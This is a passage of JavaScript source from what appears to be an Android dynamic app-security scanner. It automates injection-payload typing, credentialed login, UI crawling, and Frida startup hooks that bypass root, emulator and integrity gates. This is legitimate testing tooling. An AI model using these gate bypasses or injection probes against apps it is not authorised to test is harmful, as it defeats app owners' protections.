    if (Array.isArray(assetCatalog?.fields) && assetCatalog.fields.length) catalogNote.push(`${assetCatalog.fields.length} packaged input hint(s)`);
    const catalogSuffix = catalogNote.length ? ` The UI/WebView catalog recorded ${catalogNote.join(", ")}.` : "";
    const deepUiDisabled = ui.observations.some((item) => item?.type === "ui.discovery" && item?.deep_ui_discovery === false);
    const deepUiSuffix = deepUiDisabled
      ? " Deep UI/WebView discovery was disabled by default; enable deep_ui_discovery for an explicitly approved test app to crawl additional screens, WebView DOM, internal links, and packaged routes."
      : "";
    reason = commands.length
      ? `Targeted first-party provider and deep-link probes ran, but no first-party editable input fields were discoverable for UI input tests.${catalogSuffix}${deepUiSuffix}`
      : `No first-party providers, deep links, or editable input fields were discoverable for injection testing.${catalogSuffix}${deepUiSuffix}`;
    status = commands.length ? "inconclusive" : "skipped";
  } else {
    const typed = new Set(ui.commands
      .filter((command) => command.phase === "payload" && command.injection)
      .map((command) => `${command.probe_id || ""}|${command.injection}`)).size;
    reason = `Typed ${typed} payload${typed === 1 ? "" : "s"} into ${ui.fields} first-party input field${ui.fields === 1 ? "" : "s"} and ran ${commands.length} targeted provider/deep-link probe${commands.length === 1 ? "" : "s"}; no confirmed signal was observed.`;
    status = "inconclusive";
  }
  return {
    id: module.id,
    label: module.label,
    kind: "injection",
    safety: module.safety || "state_changing",
    status,
    reason,
    commands,
    observations: [...ui.observations, ...proxy.observations],
    data_dumps: commands.filter((command) => command?.data).map((command) => command.data),
    collaborator_hits: hits,
  };
}

async function dumpUi({ timeoutMs = 12000, retries = 2 } = {}) {
  let lastError = "";
  const attempts = Math.max(1, Number(retries) || 1);
  for (let attempt = 0; attempt < attempts; attempt += 1) {
    if (attempt === 0) await waitForInteractiveIdle();
    const dump = await adb(["shell", "uiautomator", "dump", "--compressed", "/sdcard/window_dump.xml"], { timeoutMs, maxOutput: 5000 }).catch(() => null);
    if (dump?.code === 0) {
      const xml = await adb(["shell", "cat", "/sdcard/window_dump.xml"], { timeoutMs, maxOutput: 200000 }).catch(() => null);
      if (xml?.code === 0 && xml.stdout) {
        dumpUi.lastError = "";
        return xml.stdout;
      }
      lastError = String(xml?.stderr || xml?.stdout || "UI dump was empty").trim().slice(0, 180);
    } else {
      lastError = String(dump?.stderr || dump?.stdout || "uiautomator dump failed").trim().slice(0, 180);
    }
    if (attempt + 1 < attempts) await sleep(700);
  }
  dumpUi.lastError = lastError;
  return null;
}

function uiNodes(xml) {
  const nodes = [];
  const re = /<node\b([^>]*)\/?>/g;
  let match;
  while ((match = re.exec(String(xml || "")))) {
    const attrs = match[1];
    // uiautomator switches an attribute to single quotes when its value
    // contains double quotes (for example the JSON shown under Search).
    const get = (name) => {
      const found = attrs.match(new RegExp(`(?:^|\\s)${name}=(?:"([^"]*)"|'([^']*)')`));
      return decodeXmlText(found ? (found[1] ?? found[2] ?? "") : "");
    };
    const bounds = get("bounds").match(/\[(\d+),(\d+)\]\[(\d+),(\d+)\]/);
    if (!bounds) continue;
    nodes.push({
      text: get("text"),
      contentDesc: get("content-desc"),
      className: get("class"),
      resourceId: get("resource-id"),
      package: get("package"),
      clickable: get("clickable") === "true",
      password: get("password") === "true",
      enabled: get("enabled") !== "false",
      focusable: get("focusable") === "true",
      scrollable: get("scrollable") === "true",
      checkable: get("checkable") === "true",
      checked: get("checked") === "true",
      selected: get("selected") === "true",
      bounds: { x1: Number(bounds[1]), y1: Number(bounds[2]), x2: Number(bounds[3]), y2: Number(bounds[4]) },
    });
  }
  return nodes;
}

async function tapActionButton() {
  const started = Date.now();
  const destructive = /delete|remove|reset|logout|sign out|uninstall|clear|wipe|erase/i;
  const actionable = /^(?:run|run test|test|submit|send|execute|go|start|scan|continue|next|ok|apply|save|open)$/i;
  let nodes = [];
  // The activity may still be drawing when `am start` returns.
  for (let attempt = 0; attempt < 3; attempt += 1) {
    const xml = await dumpUi().catch(() => null);
    nodes = uiNodes(xml || "");
    const usable = nodes.filter((node) => node.clickable && !destructive.test(`${node.text || ""} ${node.contentDesc || ""}`));
    const button = usable.find((node) => actionable.test(String(node.text || node.contentDesc || "").trim()))
      || usable.find((node) => /Button/i.test(node.className) && !destructive.test(`${node.text || ""} ${node.contentDesc || ""}`));
    if (button) {
      const x = Math.round((button.bounds.x1 + button.bounds.x2) / 2);
      const y = Math.round((button.bounds.y1 + button.bounds.y2) / 2);
      await adb(["shell", "input", "tap", String(x), String(y)], { timeoutMs: 15000 }).catch(() => null);
      await sleep(1800);
      const after = await dumpUi().catch(() => null);
      return {
        x,
        y,
        label: button.text || button.contentDesc || button.className || "button",
        after,
        duration_ms: Date.now() - started,
      };
    }
    await sleep(900);
  }
  return null;
}

function nodePackage(node) {
  if (node?.package) return node.package;
  const resource = String(node?.resourceId || "");
  const split = resource.indexOf(":");
  return split > 0 ? resource.slice(0, split) : "";
}

function isEditableUiNode(node) {
  return /(?:EditText|AutoCompleteTextView|MultiAutoCompleteTextView|TextInputEditText|TextField|SearchView)/i.test(String(node?.className || ""));
}

function appInputFields(nodes, packageName, limit, { includePassword = false } = {}) {
  return (nodes || []).filter((node) => {
    if (!isEditableUiNode(node)) return false;
    if (node.password && !includePassword) return false;
    if (node.enabled === false) return false;
    const owner = nodePackage(node);
    return !owner || owner === packageName;
  }).slice(0, limit);
}

function appEditFields(nodes, packageName, limit) {
  return appInputFields(nodes, packageName, limit);
}

// Associate a visible label with an input. Native forms often put the label
// in a sibling TextView instead of the EditText's own text/hint attribute.
function fieldLabelForNode(field, nodes) {
  const own = String(field?.text || field?.contentDesc || "").trim();
  if (own) return own;
  const resource = String(field?.resourceId || "").split("/").pop();
  const box = field?.bounds;
  if (box && Array.isArray(nodes)) {
    const fy = (box.y1 + box.y2) / 2;
    const fh = Math.max(1, box.y2 - box.y1);
    let best = null;
    let bestScore = Infinity;
    for (const node of nodes) {
      if (node === field || isEditableUiNode(node) || !(node.text || node.contentDesc)) continue;
      if (node.package && field.package && node.package !== field.package) continue;
      const nb = node.bounds;
      if (!nb) continue;
      const ny = (nb.y1 + nb.y2) / 2;
      const above = ny <= box.y1 + 8 && box.y1 - nb.y2 <= 140;
      const sameRow = Math.abs(ny - fy) <= Math.max(fh, 100)
        && (nb.x2 <= box.x1 + 24 || nb.x1 >= box.x2 - 24);
      if (!above && !sameRow) continue;
      const distance = above ? box.y1 - nb.y2 : Math.abs(nb.x1 - box.x1);
      const score = distance + Math.abs(ny - fy) * 0.25;
      if (score < bestScore) {
        bestScore = score;
        best = node;
      }
    }
    const label = String(best?.text || best?.contentDesc || "").trim();
    if (label && label.length <= 80) return label;
  }
  return resource || "";
}

function uiNodeLabel(node) {
  return String(node?.text || node?.contentDesc || node?.resourceId || node?.className || "").trim();
}

function numberOnlyField(field) {
  const resource = String(field?.resourceId || "");
  const label = String(field?.text || field?.contentDesc || "").trim();
  return /(?:^|[:/])(?:envelope_id|.*_number|pin|otp)$/i.test(resource)
    || /^(envelope number|could not load documents)$/i.test(label);
}

const SHIFT_KEYCODE = 59;
const KEYCODE_BY_CHAR = Object.freeze({
  " ": 62, "'": 75, "=": 70, "-": 69, "/": 76, ".": 56, ",": 55, ";": 74,
  "\\": 73, "`": 68, "[": 71, "]": 72,
});
const SHIFTED_KEYCODE_BY_CHAR = Object.freeze({
  "!": 8, "@": 9, "#": 10, "$": 11, "%": 12, "^": 13, "&": 14, "*": 15,
  "(": 16, ")": 7, "_": 69, "+": 70, "{": 71, "}": 72, "|": 73, ":": 74,
  '"': 75, "<": 55, ">": 56, "?": 76, "~": 68,
});

function keyEventForChar(char) {
  if (/[a-z]/.test(char)) return { code: 29 + char.charCodeAt(0) - 97 };
  if (/[A-Z]/.test(char)) return { code: 29 + char.charCodeAt(0) - 65, shift: true };
  if (/[0-9]/.test(char)) return { code: 7 + Number(char) };
  if (Object.prototype.hasOwnProperty.call(KEYCODE_BY_CHAR, char)) return { code: KEYCODE_BY_CHAR[char] };
  if (Object.prototype.hasOwnProperty.call(SHIFTED_KEYCODE_BY_CHAR, char)) {
    return { code: SHIFTED_KEYCODE_BY_CHAR[char], shift: true };
  }
  return null;
}

// The emulator rejects `cmd clipboard set-text` and `input text` drops quoted
// punctuation, so type payloads with raw key events. Uppercase letters and
// shifted punctuation use a shift chord; unknown characters are reported so a
// truncated payload is never submitted as the full value.
function keyEventCommandsForText(value) {
  const commands = [];
  let run = [];
  const flush = () => {
    if (!run.length) return;
    commands.push(`input keyevent ${run.join(" ")}`);
    run = [];
  };
  for (const char of String(value ?? "")) {
    const key = keyEventForChar(char);
    if (!key) {
      flush();
      return { commands, unsupported: char };
    }
    if (key.shift) {
      flush();
      commands.push(`input keycombination ${SHIFT_KEYCODE} ${key.code}`);
    } else {
      run.push(key.code);
    }
  }
  flush();
  return { commands, unsupported: null };
}

async function keyboardShown() {
  const dump = await adb(["shell", "dumpsys", "input_method"], { timeoutMs: 15000, maxOutput: 500000 }).catch(() => null);
  return /mInputShown=true/.test(String(dump?.stdout || ""));
}

function keyboardClipsContent(xml) {
  const nodes = uiNodes(xml || "");
  if (nodes.length < 2) return false;
  const root = nodes[0];
  const content = nodes[1];
  if (!root?.package || root.package !== content?.package) return false;
  return content.bounds.y2 > 0 && content.bounds.y2 < root.bounds.y2 - 80;
}

async function hideSoftKeyboard(xml = "") {
  if (!(await keyboardShown()) && !keyboardClipsContent(xml)) return false;
  // Back hides the keyboard without clearing the focused field. Escape
  // cleared the field on this emulator, so only use Back when the IME is up.
  await adb(["shell", "input", "keyevent", "4"], { timeoutMs: 10000 }).catch(() => null);
  await sleep(300);
  return true;
}

function inputText(value) {
  // adb shell input text treats %s as a space and interprets backslashes, so
  // escape the escape character and percent signs before adding the spaces.
  const text = String(value || "")
    .replace(/\\/g, "\\\\")
    .replace(/%/g, "\\%")
    .replace(/([&<>|;'"`$()])/g, "\\$1");
  return text.replace(/ /g, "%s");
}

async function runLoginModule(module, packageName, launcherActivity, credentials) {
  const username = credentials?.username || "";
  const password = credentials?.password || "";
  if (!username || !password) {
    return {
      id: module.id,
      label: module.label,
      kind: "login",
      status: "skipped",
      reason: "No username and password were stored for credentialed access.",
      observations: [],
    };
  }
  const commands = [];
  const observations = [{ type: "login.credentials", username }];
  const deadline = Date.now() + 90000;
  const cancelled = () => state.suiteCancel === state.suiteReviewId;
  const expired = () => Date.now() > deadline;
  const deviceAlive = async () => {
    const result = await adb(["get-state"], { timeoutMs: 8000 }).catch(() => null);
    return Boolean(result && result.code === 0 && /device/.test(result.stdout));
  };
  if (cancelled()) {
    return { id: module.id, label: module.label, kind: "login", status: "skipped", reason: "Android scan cancelled.", observations: [] };
  }
  if (!(await deviceAlive())) {
    return { id: module.id, label: module.label, kind: "login", status: "failed", reason: "The emulator is offline before the credentialed access check.", observations: [] };
  }
  // Root, emulator, and native startup gates only apply to the process that
  // was spawned with the hook. Force-stopping and relaunching with a plain
  // activity start brings those checks back, so the login form never appears
  // even though the bypass phase already got past them.
  const resolveHook = (name) => {
    const value = String(name || "");
    if (!value) return null;
    if (path.isAbsolute(value) && fs.existsSync(value)) return value;
    const bundled = path.join(FRIDA_DIR, path.basename(value));
    if (fs.existsSync(bundled)) return bundled;
    return fs.existsSync(value) ? value : null;
  };
  const scripts = [];
  const addHook = (name) => {
    const resolved = resolveHook(name);
    if (resolved && !scripts.includes(resolved)) scripts.push(resolved);
  };
  if (state.gate?.type === "native_gate") addHook(state.nativeGateBypassScript);
  for (const script of state.fridaStartupScripts instanceof Set ? state.fridaStartupScripts : []) addHook(script);
  let gateSpawned = false;
  try {
  const running = scripts.length ? await appProcesses(packageName).catch(() => []) : [];
  if (scripts.length && running.length) {
    observations.push({ type: "login.launch", gate: "existing_process", scripts: scripts.map((script) => path.basename(script)), username });
    await sleep(800);
  } else if (scripts.length) {
    const argv = ["frida", "-U", "-f", packageName];
    for (const script of scripts) argv.push("-l", script);
    argv.push("-q", "-t", "90");
    run(argv, { timeoutMs: 100000, maxOutput: 30000 }).catch(() => null);
    gateSpawned = true;
    observations.push({ type: "login.launch", gate: "startup_hooks", scripts: scripts.map((script) => path.basename(script)), username });
    await sleep(6500);
  } else {
    await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
    await waitForProcessGone(packageName);
    await sleep(1000);
    await launchApp(packageName, launcherActivity).catch(() => null);
    await sleep(6000);
  }
  if (cancelled()) {
    return { id: module.id, label: module.label, kind: "login", status: "skipped", reason: "Android scan cancelled.", observations };
  }
  if (expired()) {
    return { id: module.id, label: module.label, kind: "login", status: "inconclusive", reason: "The credentialed access check exceeded its 90s deadline before the login UI was ready.", observations };
  }
  let firstXml = await dumpUi({ timeoutMs: 12000, retries: 3 });
  if (!firstXml) {
    const alive = await deviceAlive();
    const detail = dumpUi.lastError ? ` uiautomator: ${dumpUi.lastError}` : "";
    return {
      id: module.id,
      label: module.label,
      kind: "login",
      status: alive ? "inconclusive" : "failed",
      reason: alive
        ? `Could not dump the login UI with uiautomator.${detail}`
        : "The emulator went offline before the login UI could be inspected.",
      observations,
    };
  }
  const gateNodes = uiNodes(firstXml);
  const crashDialog = gateNodes.find((node) => /keeps stopping|has stopped|isn't responding|is not responding|not responding/i.test(`${node.text} ${node.contentDesc}`));
  if (crashDialog) {
    observations.push({ type: "login.crash_dialog", text: crashDialog.text || crashDialog.contentDesc || "app stopped" });
    const close = gateNodes.find((node) => node.clickable && /close app|app info/i.test(`${node.text} ${node.contentDesc}`));
    if (close) await tapUiNode(close).catch(() => null);
    await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
    await sleep(1000);
    if (scripts.length) {
      const argv = ["frida", "-U", "-f", packageName];
      for (const script of scripts) argv.push("-l", script);
      argv.push("-q", "-t", "90");
      run(argv, { timeoutMs: 100000, maxOutput: 30000 }).catch(() => null);
      gateSpawned = true;
      await sleep(6500);
      const retryStart = await dumpUi({ timeoutMs: 12000, retries: 2 });
      if (retryStart) firstXml = retryStart;
    } else {
      await launchApp(packageName, launcherActivity).catch(() => null);
      await sleep(6000);
      const retryStart = await dumpUi();
      if (retryStart) firstXml = retryStart;
    }
  }
  const anr = gateNodes.find((node) => /isn't responding|is not responding|not responding/i.test(`${node.text} ${node.contentDesc}`));
  if (anr) {
    const launcher = /launcher|system ui|android system/i.test(`${anr.text} ${anr.contentDesc}`);
    const choice = gateNodes.find((node) => node.clickable && (launcher ? /^wait$/i.test(node.text) : /close app/i.test(node.text)));
    observations.push({ type: "login.anr", target: anr.text || anr.contentDesc, choice: choice?.text || null });
    if (choice) {
      await tapUiNode(choice).catch(() => null);
      await sleep(2000);
      if (launcher) {
        await launchApp(packageName, launcherActivity).catch(() => null);
        await sleep(6000);
        const retryXml = await dumpUi();
        if (retryXml) firstXml = retryXml;
      }
    }
  }
  const firstText = String(firstXml);
  if ((/Something went wrong/i.test(firstText) && /Google Play/i.test(firstText))
    || /pairip\.licensecheck/i.test(firstText)) {
    return {
      id: module.id,
      label: module.label,
      kind: "login",
      status: "skipped",
      reason: "The app is protected by Google Play PairIP licensing and the emulator cannot pass the license check. It shows 'Something went wrong / Check that Google Play is enabled' instead of the app's login screen. Use the licensed Play build on a device with Google Play, or test credentialed access manually on a physical device.",
      observations: [{ type: "login.gate", gate: "pairip", message: "Google Play PairIP license check" }],
    };
  }
  if (cancelled()) {
    return { id: module.id, label: module.label, kind: "login", status: "skipped", reason: "Android scan cancelled.", observations };
  }
  if (expired()) {
    return { id: module.id, label: module.label, kind: "login", status: "inconclusive", reason: "The credentialed access check exceeded its 90s deadline before the login UI was ready.", observations };
  }
  if (!(await deviceAlive())) {
    return { id: module.id, label: module.label, kind: "login", status: "failed", reason: "The emulator went offline before the login UI could be inspected.", observations };
  }
  let currentXml = firstXml;
  let fields = uiNodes(currentXml).filter((node) => /EditText/i.test(node.className));
  if (!fields.length) {
    // The first screen is often a landing/onboarding page. Tap a sign-in
    // affordance and re-dump before declaring the login form unavailable.
    const entry = uiNodes(currentXml).find((node) => node.clickable && /sign in|log in|login|continue|get started|email|account|profile/i.test(`${node.text} ${node.contentDesc}`));
    if (entry) {
      const x = Math.round((entry.bounds.x1 + entry.bounds.x2) / 2);
      const y = Math.round((entry.bounds.y1 + entry.bounds.y2) / 2);
      await adb(["shell", "input", "tap", String(x), String(y)], { timeoutMs: 15000 }).catch(() => null);
      commands.push({ id: "login-entry", argv: ["shell", "input", "tap", String(x), String(y)], exit_code: 0, stdout: "[login entry control tapped]", stderr: "", timed_out: false, duration_ms: 0 });
      observations.push({ type: "login.navigate", label: entry.text || entry.contentDesc });
      await sleep(2500);
      const nextXml = await dumpUi();
      if (nextXml) {
        currentXml = nextXml;
        fields = uiNodes(currentXml).filter((node) => /EditText/i.test(node.className));
      }
    }
  }
  if (!fields.length) {
    const screen = uiNodes(currentXml)
      .filter((node) => node.text || node.contentDesc)
      .slice(0, 8)
      .map((node) => node.text || node.contentDesc)
      .filter(Boolean);
    const screenText = screen.join(" | ");
    const foreground = await topActivityName().catch(() => null);
    const inApp = foreground && (foreground.startsWith(`${packageName}/`) || foreground.startsWith(`${packageName}.`));
    const blocked = /root|emulator|frida|tamper|integrity|keeps stopping|isn't responding|sign in|log in|login|password/i.test(screenText);
    if (scripts.length && inApp && !blocked && screenText) {
      observations.push({ type: "login.session", activity: foreground, kept: true });
      return {
        id: module.id,
        label: module.label,
        kind: "login",
        status: "confirmed",
        authenticated_activity: relativeActivityName(packageName, foreground),
        credential_username: username || null,
        reason: "The defense bypass left the app signed in. Credentialed access kept that session instead of restarting the app without the bypass.",
        observations,
        commands,
      };
    }
    return {
      id: module.id,
      label: module.label,
      kind: "login",
      status: "inconclusive",
      reason: /isn't responding|is not responding|not responding/i.test(screenText)
        ? `The emulator UI is unresponsive: ${screenText}. Restart the emulator and retry.`
        : `No editable login fields were found. First screen: ${screenText || "empty"}.`,
      observations: observations.length ? observations : [{ type: "login.screen", texts: screen }],
      commands,
    };
  }
  fields.sort((a, b) => a.bounds.y1 - b.bounds.y1);
  const passwordField = fields.find((node) => node.password) || fields[1] || fields[0];
  const usernameField = fields.find((node) => node !== passwordField) || fields[0];
  const fill = async (field, value, id) => {
    const x = Math.round((field.bounds.x1 + field.bounds.x2) / 2);
    const y = Math.round((field.bounds.y1 + field.bounds.y2) / 2);
    await adb(["shell", "input", "tap", String(x), String(y)], { timeoutMs: 15000 }).catch(() => null);
    await adb(["shell", "input", "text", inputText(value)], { timeoutMs: 30000 }).catch(() => null);
    commands.push({ id, argv: ["shell", "input", "text", "[redacted]"], exit_code: 0, stdout: "[credential supplied; value redacted]", stderr: "", timed_out: false, duration_ms: 0 });
  };
  await fill(usernameField, username, "login-username");
  if (passwordField && passwordField !== usernameField) await fill(passwordField, password, "login-password");

  // Tapping a field opens the soft keyboard. This activity uses ADJUST_PAN,
  // so the window shifts and the submit button no longer sits at the bounds
  // from the first dump. Close the IME and re-dump before locating it.
  const imeShown = async () => {
    const dump = await adb(["shell", "dumpsys", "input_method"], { timeoutMs: 15000, maxOutput: 200000 }).catch(() => null);
    return /mInputShown=true/.test(String(dump?.stdout || ""));
  };
  if (await imeShown()) {
    await adb(["shell", "input", "keyevent", "111"], { timeoutMs: 10000 }).catch(() => null);
    await sleep(600);
    if (await imeShown()) {
      await adb(["shell", "input", "keyevent", "4"], { timeoutMs: 10000 }).catch(() => null);
      await sleep(600);
    }
    observations.push({ type: "login.keyboard", dismissed: true });
  }
  const refreshedXml = await dumpUi();
  if (refreshedXml) currentXml = refreshedXml;
  const refreshedNodes = uiNodes(currentXml);
  const buttons = refreshedNodes.filter((node) => node.clickable && /login|sign in|log in|continue|submit|next/i.test(`${node.text} ${node.contentDesc}`));
  const button = buttons[0];
  let submitted = false;
  if (button) {
    const x = Math.round((button.bounds.x1 + button.bounds.x2) / 2);
    const y = Math.round((button.bounds.y1 + button.bounds.y2) / 2);
    await adb(["shell", "input", "tap", String(x), String(y)], { timeoutMs: 15000 }).catch(() => null);
    commands.push({ id: "login-submit", argv: ["shell", "input", "tap", String(x), String(y)], exit_code: 0, stdout: "[login control tapped]", stderr: "", timed_out: false, duration_ms: 0 });
    observations.push({ type: "login.submit", control: button.text || button.contentDesc || null, x, y });
    submitted = true;
  } else {
    // Some forms only expose an IME action. Submit from the focused password
    // field instead of guessing coordinates.
    await adb(["shell", "input", "keyevent", "66"], { timeoutMs: 10000 }).catch(() => null);
    commands.push({ id: "login-submit", argv: ["shell", "input", "keyevent", "66"], exit_code: 0, stdout: "[login submitted with IME action]", stderr: "", timed_out: false, duration_ms: 0 });
    observations.push({ type: "login.submit", control: "ime-action" });
    submitted = true;
  }

  const statusText = (nodes) => String(
    (nodes.find((node) => /(?:^|\/)(?:status|message|error|feedback)$/i.test(node.resourceId || ""))?.text)
    || "",
  ).trim();
  const redact = (value) => String(value || "")
    .split(username).join("[username]")
    .split(password).join("[password]");
  // Login is an asynchronous network request (the sample app allows 8s to
  // connect and 12s to read). Poll instead of deciding after a fixed 4s, and
  // surface the app's own status text so a backend error is not reported as a
  // mysterious "still on the login screen".
  let secondXml = null;
  let loginStatus = "";
  let failure = "";
  let success = false;
  const pollUntil = Math.min(deadline, Date.now() + 30000);
  while (Date.now() < pollUntil) {
    secondXml = await dumpUi();
    if (!secondXml) break;
    const secondNodes = uiNodes(secondXml);
    const status = statusText(secondNodes);
    if (status) loginStatus = status;
    const passwordStillVisible = secondNodes.some((node) => node.password);
    if (!passwordStillVisible) {
      success = true;
      break;
    }
    const screenText = secondNodes.map((node) => node.text || node.contentDesc).filter(Boolean).join(" | ");
    const failed = screenText.match(/sign[ -]?in failed:\s*([^|]+)/i)
      || screenText.match(/(?:login|sign[ -]?in) (?:failed|error)[:\s]+([^|]+)/i);
    if (failed) {
      failure = failed[1].trim();
      break;
    }
    if (/enter a username and password/i.test(screenText)) {
      failure = "The app reports that the username or password field is empty after the automation filled it.";
      break;
    }
    await sleep(1500);
  }
  if (!secondXml) {
    return {
      id: module.id,
      label: module.label,
      kind: "login",
      status: "inconclusive",
      reason: "The UI became unavailable after submitting the stored credentials. The emulator or app may have crashed; check the logcat and emulator state.",
      observations,
      commands,
    };
  }
  let authenticatedActivity = null;
  if (success) {
    await sleep(500);
    let foreground = await topActivityName().catch(() => null);
    const inApp = (value) => Boolean(value && (value.startsWith(`${packageName}/`) || value.startsWith(`${packageName}.`)));
    // The activity transition can briefly leave the launcher as the resumed
    // task while the app is still starting its authenticated screen.
    for (let attempt = 0; attempt < 6 && !inApp(foreground); attempt += 1) {
      await sleep(500);
      foreground = await topActivityName().catch(() => null);
    }
    authenticatedActivity = inApp(foreground) ? relativeActivityName(packageName, foreground) : null;
  }
  const redactedStatus = redact(loginStatus);
  observations.push({
    type: "login.attempt",
    fields: fields.length,
    submitted,
    success,
    status: redactedStatus || null,
  });
  if (!success) {
    const finalScreen = uiNodes(secondXml || currentXml)
      .map((node) => `${node.text || ""} ${node.contentDesc || ""}`)
      .filter(Boolean)
      .join(" | ");
    const gate = playIntegrityGateFromText([
      await readRecentLogcat(packageName).catch(() => ""),
      await readCrashBuffer().catch(() => ""),
      loginStatus,
      failure,
      finalScreen,
    ].join("\n"));
    if (gate) {
      state.gate = gate;
      observations.push({
        type: "login.gate",
        gate: "play_integrity",
        code: gate.code,
        message: gate.detail,
      });
      return {
        id: module.id,
        label: module.label,
        kind: "login",
        status: "skipped",
        reason: gate.reason,
        observations,
        commands,
      };
    }
  }
  if (!success && failure) {
    return {
      id: module.id,
      label: module.label,
      kind: "login",
      status: "failed",
      reason: `The app rejected the stored credentials or could not complete sign-in: ${redact(failure)}.`,
      observations,
      commands,
    };
  }
  return {
    id: module.id,
    label: module.label,
    kind: "login",
    status: success ? "confirmed" : "inconclusive",
    authenticated_activity: authenticatedActivity,
    credential_username: username || null,
    reason: success
      ? `The app accepted the stored credentials${username ? ` for ${username}` : ""} and left the login screen.`
      : `The login screen is still visible after submitting the stored credentials${username ? ` for ${username}` : ""}.${redactedStatus ? ` App status: ${redactedStatus}.` : " No status text was exposed."} The flow may need different field selectors, an OTP, or manual interaction.`,
    observations,
    commands,
  };
  } finally {
    if (gateSpawned) await stopFridaSessions(packageName).catch(() => null);
  }
}

async function tapUiNode(node) {
  const x = Math.round((node.bounds.x1 + node.bounds.x2) / 2);
  const y = Math.round((node.bounds.y1 + node.bounds.y2) / 2);
  return adb(["shell", "input", "tap", String(x), String(y)], { timeoutMs: 15000 });
}

async function runExercisePlan(exercise, { packageName = "", launcherActivity = null, credentials = null } = {}) {
  const results = [];
  const steps = Array.isArray(exercise?.steps) ? exercise.steps : [];
  for (const step of steps) {
    if (!step) continue;
    if (step.type === "login") {
      const started = Date.now();
      const loginResult = await runLoginModule({
        id: "exercise-login",
        label: "Credentialed access",
        kind: "login",
        safety: step.safety || "state_changing",
      }, packageName, launcherActivity, credentials).catch((error) => ({ status: "failed", reason: String(error?.message || error) }));
      results.push({
        id: step.id || "exercise:login",
        label: step.label || "Credentialed access",
        status: loginResult.status === "confirmed" ? "succeeded" : loginResult.status || "inconclusive",
        reason: loginResult.reason || null,
        observations: loginResult.observations || [],
        duration_ms: Date.now() - started,
      });
      continue;
    }
    if (step.sleep) {
      await sleep(Math.min(15000, Math.max(0, Number(step.sleep) || 0)));
      results.push({ id: step.id || null, label: step.label || null, status: "succeeded", duration_ms: Number(step.sleep) || 0 });
      continue;
    }
    if (!Array.isArray(step.argv) || !step.argv.length) continue;
    const started = Date.now();
    const result = await adb(step.argv, { timeoutMs: Number(step.timeoutMs) || 15000 }).catch((error) => ({ code: -1, stdout: "", stderr: String(error?.message || error) }));
    results.push({
      id: step.id || null,
      label: step.label || null,
      argv: step.argv,
      deep_link: step.deepLink || null,
      status: result.code === 0 ? "succeeded" : "failed",
      exit_code: result.code,
      stdout: String(result.stdout || "").slice(0, 2000),
      stderr: String(result.stderr || "").slice(0, 1000),
      duration_ms: Date.now() - started,
    });
  }
  // Random monkey events reach screens but often never press the button that
  // generates authenticated traffic. Do one visible, non-destructive tap and
  // a scroll after the scripted steps so UI-driven apps (including Flutter and
  // React Native, once accessibility exposes semantics) produce activity.
  const tap = await tapActionButton().catch(() => null);
  await adb(["shell", "input", "swipe", "540", "1500", "540", "500", "300"], { timeoutMs: 15000 }).catch(() => null);
  await sleep(800);
  results.push({
    id: "exercise:ui-controls",
    label: "Exercise a visible non-destructive control",
    status: tap ? "succeeded" : "inconclusive",
    reason: tap ? `Tapped ${tap.label}` : "No safe actionable control was visible.",
    duration_ms: tap?.duration_ms || 0,
  });
  return results;
}

async function handleSuite(payload) {
  clearStaleSuite();
  const reviewId = String(payload.review_id || "");
  if (!/^[A-Za-z0-9_-]+$/.test(reviewId)) {
    return { status: 400, body: { error: "A valid review_id is required." } };
  }
  const apkRelative = String(payload.apk_path || "");
  const apkFile = path.resolve(DATA_DIR, apkRelative);
  if (!apkFile.startsWith(`${DATA_DIR}${path.sep}`)) {
    return { status: 400, body: { error: "apk_path must stay inside the review data directory." } };
  }
  if (!fs.existsSync(apkFile)) {
    return { status: 400, body: { error: "The uploaded package is not available." } };
  }
  const filename = String(payload.filename || path.basename(apkFile)).toLowerCase();
  if (filename.endsWith(".aab")) {
    return { status: 200, body: { status: "skipped", reason: "AAB dynamic verification is not enabled. Upload an APK or APKS.", modules: [] } };
  }
  const credentials = payload.credentials && typeof payload.credentials === "object" ? payload.credentials : null;
  const modules = Array.isArray(payload.modules) ? payload.modules : [];
  state.gateHints = Array.isArray(payload.gate_hints) ? payload.gate_hints : [];
  // The API runs one module per /suite request. Keep the installed package
  // between requests so a login or an authenticated session survives, then
  // remove it at the end of the run.
  const keepInstalled = Boolean(payload.keep_installed);
  const cleanupInstalled = Boolean(payload.cleanup_installed);
  const cleanupThirdParty = Boolean(payload.cleanup_third_party);
  if (!modules.length) {
    return { status: 400, body: { error: "At least one Android scan module is required." } };
  }
  state.suiteReviewId = reviewId;
  state.deviceReviewId = reviewId;
  state.suiteCancel = null;
  const deviceMode = normalizeDeviceMode(payload.device_mode);
  const useInstalledApp = payload.use_installed_app !== undefined
    ? Boolean(payload.use_installed_app)
    : deviceMode !== "emulator";
  if (payload.reset_gate === true || state.gateReviewId !== reviewId) {
    state.exerciseDoneFor = null;
    state.gate = null;
    state.gateBypassed = false;
    state.nativeGateBypassScript = null;
    state.gateReviewId = reviewId;
  }
  const needsEmulator = modules.some((module) => module.kind !== "skip");
  if (!needsEmulator) {
    return {
      status: 200,
      body: {
        status: "skipped",
        reason: "All selected modules require instrumentation that is not enabled in this build.",
        modules: modules.map((module) => ({
          id: module.id,
          label: module.label,
          kind: module.kind || "skip",
          safety: module.safety || "read_only",
          status: "skipped",
          reason: module.reason || "Module is not available.",
        })),
        duration_ms: 0,
      },
    };
  }

  const nativeAbis = await apkNativeAbis(apkFile, filename).catch(() => []);
  const prepared = await prepareEmulatorForPackage({ apkFile, filename, nativeAbis, deviceMode });
  if (!prepared.ok) {
    return {
      status: 200,
      body: {
        status: "skipped",
        reason: prepared.reason,
        modules: modules.map((module) => ({
          id: module.id,
          label: module.label,
          kind: module.kind || "skip",
          safety: module.safety || "read_only",
          status: "skipped",
          reason: prepared.reason,
        })),
        duration_ms: 0,
        api_level: state.apiLevel || null,
        device_mode: deviceMode,
      },
    };
  }
  const encryptionPublicKey = typeof payload.encryption_public_key === "string"
    && payload.encryption_public_key.includes("BEGIN PUBLIC KEY")
    ? payload.encryption_public_key
    : null;
  state.suiteEnvelopeKey = encryptionPublicKey;
  beginRun();
  state.suiteActive = true;
  const started = Date.now();
  let installed = { packageName: null, method: "not_installed", installedByRunner: false };
  let activePackageName = null;
  const results = [];
  state.suiteProgress = {
    reviewId,
    status: "running",
    startedAt: started,
    total: modules.length,
    completed: 0,
    current: null,
    commands: [],
    observations: [],
